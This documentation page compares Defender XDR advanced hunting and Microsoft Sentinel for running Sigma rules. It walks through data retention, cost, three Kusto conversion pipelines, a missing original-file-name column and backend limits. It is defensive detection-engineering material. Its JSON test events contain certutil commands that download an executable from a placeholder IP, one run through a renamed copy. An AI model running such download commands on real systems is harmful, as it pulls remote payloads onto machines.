---
icon: shield
title: Sentinel vs Defender
description: How Defender advanced hunting and Microsoft Sentinel differ for Sigma rules.
badges: ["kusto", "microsoft_xdr", "sentinel_asim"]
---

Microsoft sells two products that both answer to KQL. [Defender XDR](/docs/defender) [advanced hunting](/docs/defender/hunting) queries the telemetry that Defender's own sensors collect. Microsoft Sentinel queries a Log Analytics workspace that holds whatever you connect to it. Both now live in the same Defender portal, so a hunter can open one query window and reach both.

That shared window hides real differences. The two stores use different tables and column names, keep data for different lengths of time, charge differently and run rules on different schedules. A Sigma rule has to be converted for the store it will run against, and the [Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto) ships three [pipelines](/docs/pipelines) for that job. This page compares the two stores and shows where each pipeline helps and where it breaks.

## Two data stores

The table below sums up the differences that matter for detection work. The rest of the page explains each row.

| | Defender XDR advanced hunting | Microsoft Sentinel |
|---|---|---|
| Data | Defender's own tables, such as `DeviceProcessEvents` and `IdentityLogonEvents` | Any connected source, such as `SecurityEvent`, `Event` (Sysmon), `Syslog` and `CommonSecurityLog`, plus Defender tables you stream in |
| Time column | `Timestamp` | `TimeGenerated` |
| History | 30 days | 90 days in the analytics tier by default, up to 2 years, and up to 12 years in the data lake tier |
| Cost | Included in the Defender licence | Charged per GB you ingest into the analytics tier |
| Rule types | Custom detection rules, from continuous to every 24 hours | Scheduled rules (every 5 minutes to every 14 days) and NRT rules (every minute) |
| Sigma pipeline | `microsoft_xdr` | `sentinel_asim` or `azure_monitor`, or `microsoft_xdr` for streamed Defender tables |

The two portals are merging. Microsoft has said that Sentinel will leave the Azure portal after [31 March 2027](https://www.helpnetsecurity.com/2026/01/30/microsoft-transitioning-sentinel-to-defender-timeline/), after first setting July 2026. In the Defender portal, advanced hunting can query Sentinel tables next to Defender tables, and Microsoft now [recommends custom detections](https://learn.microsoft.com/en-us/azure/sentinel/compare-analytics-rules-custom-detections) as the rule type for new work. Analytics rules remain the tool for data that does not come from Defender, such as firewall, SaaS and custom logs.

## Retention and history

Advanced hunting keeps 30 days of Defender data. That is enough for most alerting and for a fresh hunt, but it is short for an investigation that starts months after the intrusion. Sentinel keeps workspace data for 90 days by default, and you can pay to keep it longer or move it to the cheaper [data lake tier](https://learn.microsoft.com/en-us/azure/sentinel/datalake/sentinel-lake-overview). Data in the lake tier is not available to analytics rules, so it serves investigations rather than detections.

> [!FIELD] Microsoft, 2021
> In its deep dive on the Solorigate second stage, Microsoft concluded that a [protracted operation](https://www.microsoft.com/en-us/security/blog/2021/01/20/deep-dive-into-the-solorigate-second-stage-activation-from-sunburst-to-teardrop-and-raindrop/) like SolarWinds needs months of historical data to investigate. A 30-day hunting window would have held none of the initial access. If you hunt in advanced hunting, stream the Defender tables you care about into a store that keeps them longer.

## Cost and coverage

Defender data costs nothing extra to query in advanced hunting, because the licence pays for it. Sentinel bills by the volume you ingest, and that pushes teams to drop noisy tables. Every table you drop is a set of rules you cannot run, so decide which detections you need before you trim the data.

Streaming Defender tables into Sentinel is the common compromise. It lets Sentinel rules and long-term hunts use Defender's process data, at the cost of paying to ingest it. The [log plans](https://learn.microsoft.com/en-us/azure/sentinel/log-plans) page sets out which tier each table can use.

> [!FIELD] Microsoft, 2023
> Microsoft first heard of the Storm-0558 email intrusions when a customer [reported anomalous Exchange Online data access](https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/). In July 2023, after the investigation, Microsoft said it would give [detailed email access logs](https://www.microsoft.com/en-us/security/blog/2023/07/19/expanding-cloud-logging-to-give-customers-deeper-security-visibility/) to Audit Standard customers, which had only been part of Audit Premium. Licensing decides what you can detect long before a rule does.

## One rule, three pipelines

Each pipeline targets a different set of tables. `microsoft_xdr` writes queries for Defender's `Device*` tables. `sentinel_asim` writes queries for the [ASIM](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent) parser functions such as `imProcessCreate`, which merge [Sysmon](/docs/sources), Windows Security events, Defender and other EDRs into one schema. `azure_monitor` writes queries for the `SecurityEvent` table.

The rule below looks for certutil downloading a file from a command shell. Switch the target to compare the three queries.

```sigma live targets="kusto@microsoft_xdr,kusto@sentinel_asim,kusto@azure_monitor" focus="6-12" [Certutil from cmd]
title: Certutil download from cmd
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  parent:
    ParentImage|endswith: '\cmd.exe'
  condition: img and cli and parent
```
```json events
[
  {"_expect": true, "_note": "download from cmd", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"},
  {"_expect": false, "_note": "cert check", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verify cert.cer", "ParentImage": "C:\\Windows\\System32\\cmd.exe"},
  {"_expect": false, "_note": "PowerShell parent", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"}
]
```

The three queries differ in more than column names. Defender records the parent in the same row as the child, in `InitiatingProcessFolderPath`. ASIM has two candidate columns for the parent, so the pipeline checks both `ParentProcessName` and `ActingProcessName`. The `SecurityEvent` query reads event 4688, which records the parent path in `ParentProcessName`.

> [!WARNING] azure_monitor sends everything to SecurityEvent
> The `azure_monitor` pipeline maps every Windows category, including file, registry and network events, to `SecurityEvent`. Sysmon data collected by the Azure Monitor Agent lands in the `Event` table, which is where the [ASIM Sysmon parser](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimProcessEvent/Parsers/ASimProcessCreateMicrosoftSysmon.yaml) reads it. A Sysmon registry rule converted with `azure_monitor` runs without error and never matches.

## Choosing a pipeline

Microsoft's position is that Sentinel content should be source-agnostic, and ASIM is its tool for that. A rule written against `imProcessCreate` keeps working when you swap Sysmon for Defender, or add a third-party EDR that has an ASIM parser. That argument is strongest for teams with mixed endpoint fleets.

The counter-argument is that ASIM normalises column names but not always their meaning, and the next section shows a case. Parser functions also do work at query time, so they cost more to run than a query on one table.

I would use `microsoft_xdr` wherever the data is Defender's, including in Sentinel when you stream the Defender tables. It has the richest columns and one dialect for both portals. Use `sentinel_asim` when Sentinel holds process data from several sensors, and test each parser you rely on. Keep `azure_monitor` for rules on the Windows Security log (`service: security`), which is the data it was built for.

> [!FIELD] Microsoft Threat Intelligence, 2023
> Microsoft's [Volt Typhoon report](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/) published its hunting queries twice. One set queries `DeviceProcessEvents` for Defender customers, and a separate set targets Sentinel. Even Microsoft maintains the two dialects side by side, which is the job a Sigma rule and two pipelines can do for you.

## The missing column

Original file names catch [renamed binaries](/docs/deeper/renamed), because the name in the file's version resource survives a rename. Defender stores it in `ProcessVersionInfoOriginalFileName`. Windows event 4688 has no such field, so `azure_monitor` cannot convert a rule that uses it.

ASIM should handle it, because its process schema has a `TargetProcessFileOriginalName` column. Yet the `sentinel_asim` pipeline maps `OriginalFileName` to `TargetProcessFilename`, and then rejects its own choice because that column is not in its schema list.

Before reading on, try to make the rule below convert for `kusto@sentinel_asim` without losing the renamed copy. Deleting the `OriginalFileName` line makes it convert, but watch what happens to the events.

```sigma live targets="kusto@microsoft_xdr,kusto@sentinel_asim,kusto@azure_monitor" focus="6-8" [Exercise]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
```
```json events
[
  {"_expect": true, "_note": "certutil download", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": true, "_note": "renamed copy", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "cert check", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -verify cert.cer"}
]
```

Removing the line costs you the renamed copy, and the events show it. The fix belongs in a pipeline instead. With [sigma-cli](https://github.com/SigmaHQ/sigma-cli), add a small pipeline whose priority is below the built-in one, so it renames the field before `sentinel_asim` checks it.

```yaml [pipelines/asim_original_file_name.yml]
name: ASIM original file name
priority: 5
transformations:
  - id: asim_original_file_name
    type: field_name_mapping
    mapping:
      OriginalFileName: TargetProcessFileOriginalName
```
```bash
sigma convert -t kusto -p sentinel_asim -p pipelines/asim_original_file_name.yml rules/
```

The editor on this page applies its own pipelines after the built-in ones, so the solution below uses the plain `kusto` target and a pipeline that does the whole ASIM mapping for this rule. It is short, and it shows how little a pipeline needs for one table.

```sigma live targets="kusto" focus="6-8" [Solution]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
```
```json events
[
  {"_expect": true, "_note": "certutil download", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": true, "_note": "renamed copy", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "cert check", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -verify cert.cer"}
]
```
```yaml pipeline target="kusto" focus="8"
name: ASIM process creation
priority: 10
transformations:
  - id: asim_fields
    type: field_name_mapping
    mapping:
      Image: TargetProcessName
      OriginalFileName: TargetProcessFileOriginalName
      CommandLine: TargetProcessCommandLine
postprocessing:
  - id: asim_table
    type: simple_template
    template: |-
      imProcessCreate
      | where {query}
```

> [!WARNING] Same column name, different meaning
> Check the parsers before you trust the column. In the [Azure-Sentinel parsers](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent/Parsers), only the Defender parser fills `TargetProcessFileOriginalName`. The Sysmon parser puts the original file name into `TargetProcessFilename`, while the Defender and Windows event parsers put the real file name there. On Sysmon data, the converted rule above still misses the renamed copy.

## Known limits

The Kusto backend has gaps that every target shares, and a few that belong to one pipeline. The table lists the ones found while writing this page, all reproduced with the backend version these docs use.

| Rule feature | `microsoft_xdr` | `sentinel_asim` | `azure_monitor` |
|---|---|---|---|
| `process_access` category | Error, no table | Error, no table | Error, no table |
| Correlation rules | Not supported | Not supported | Not supported |
| `Computer` field | Error, no mapping | Error, maps to `DvcHostname`, then rejects it | Works |
| IPv6 in `cidr` | Uses `ipv4_is_in_range` | Uses `ipv4_is_in_range` | Uses `ipv4_is_in_range` |
| `Initiated` (Sysmon network) | Dropped without warning | Becomes `NetworkDirection =~ "true"` | Dropped without warning |

The rule below shows the last two rows. It looks for outbound connections to a documentation range in IPv4 and IPv6.

```sigma live targets="kusto@microsoft_xdr,kusto@sentinel_asim,kusto@azure_monitor" focus="7-11" [Network limits]
title: Outbound to a watched range
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Initiated: 'true'
    DestinationIp|cidr:
      - '203.0.113.0/24'
      - '2001:db8::/32'
    DestinationPort: 443
  condition: selection
```
```json events
[
  {"_expect": true, "_note": "IPv4 outbound", "Initiated": "true", "DestinationIp": "203.0.113.25", "DestinationPort": 443},
  {"_expect": true, "_note": "IPv6 outbound", "Initiated": "true", "DestinationIp": "2001:db8::25", "DestinationPort": 443},
  {"_expect": false, "_note": "inbound", "Initiated": "false", "DestinationIp": "203.0.113.25", "DestinationPort": 443}
]
```

The events match as expected, because they test the Sigma logic. The converted queries tell a different story. KQL's `ipv4_is_in_range` cannot parse an IPv6 address, so the IPv6 range in every query matches nothing. Hand-edit those lines to `ipv6_is_in_range` before you deploy.

The direction check breaks in two ways. Defender and `SecurityEvent` lose it, so the queries also return inbound connections. ASIM keeps it but compares it with `"true"`, while the [ASIM Defender parser](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimNetworkSession/Parsers/ASimNetworkSessionMicrosoft365Defender.yaml) only ever writes `Outbound`, `Inbound`, `Listen` or `Unknown`. That same parser shows the Defender equivalent: outbound rows have an `ActionType` of `ConnectionSuccess`, `ConnectionFailed` or `ConnectionRequest`.

> [!TIP] Fix the host field in a pipeline
> The `Computer` error has a one-line fix for Defender in sigma-cli. A pipeline that maps `Computer` to `DeviceName`, with a priority below 10, runs before `microsoft_xdr` and gives it a column it knows. The ASIM pipeline lists a placeholder called `Dvc fields` instead of real host columns, so no mapping gets a host field past it.

## References

- [pySigma Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto)
- [Azure-Sentinel: ASIM process event parsers](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent)
- [Azure-Sentinel: ASIM network session parser for Defender](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimNetworkSession/Parsers/ASimNetworkSessionMicrosoft365Defender.yaml)
- [Microsoft Learn: Compare analytics rules and custom detections](https://learn.microsoft.com/en-us/azure/sentinel/compare-analytics-rules-custom-detections)
- [Microsoft Learn: Advanced hunting overview](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-overview)
- [Microsoft Learn: Log retention plans in Microsoft Sentinel](https://learn.microsoft.com/en-us/azure/sentinel/log-plans)
- [Microsoft Learn: Microsoft Sentinel data lake](https://learn.microsoft.com/en-us/azure/sentinel/datalake/sentinel-lake-overview)
- [Microsoft Learn: Scheduled analytics rules](https://learn.microsoft.com/en-us/azure/sentinel/scheduled-rules-overview)
- [Microsoft Learn: Near-real-time rules](https://learn.microsoft.com/en-us/azure/sentinel/near-real-time-rules)
- [Microsoft Learn: Microsoft Sentinel in the Defender portal](https://learn.microsoft.com/en-us/azure/sentinel/microsoft-sentinel-defender-portal)
- [Help Net Security: New timeline for the Sentinel transition](https://www.helpnetsecurity.com/2026/01/30/microsoft-transitioning-sentinel-to-defender-timeline/)
- [Microsoft: Volt Typhoon targets US critical infrastructure](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/)
- [Microsoft: Solorigate second-stage activation](https://www.microsoft.com/en-us/security/blog/2021/01/20/deep-dive-into-the-solorigate-second-stage-activation-from-sunburst-to-teardrop-and-raindrop/)
- [Microsoft: Analysis of Storm-0558 techniques](https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/)
- [Microsoft: Expanding cloud logging](https://www.microsoft.com/en-us/security/blog/2023/07/19/expanding-cloud-logging-to-give-customers-deeper-security-visibility/)
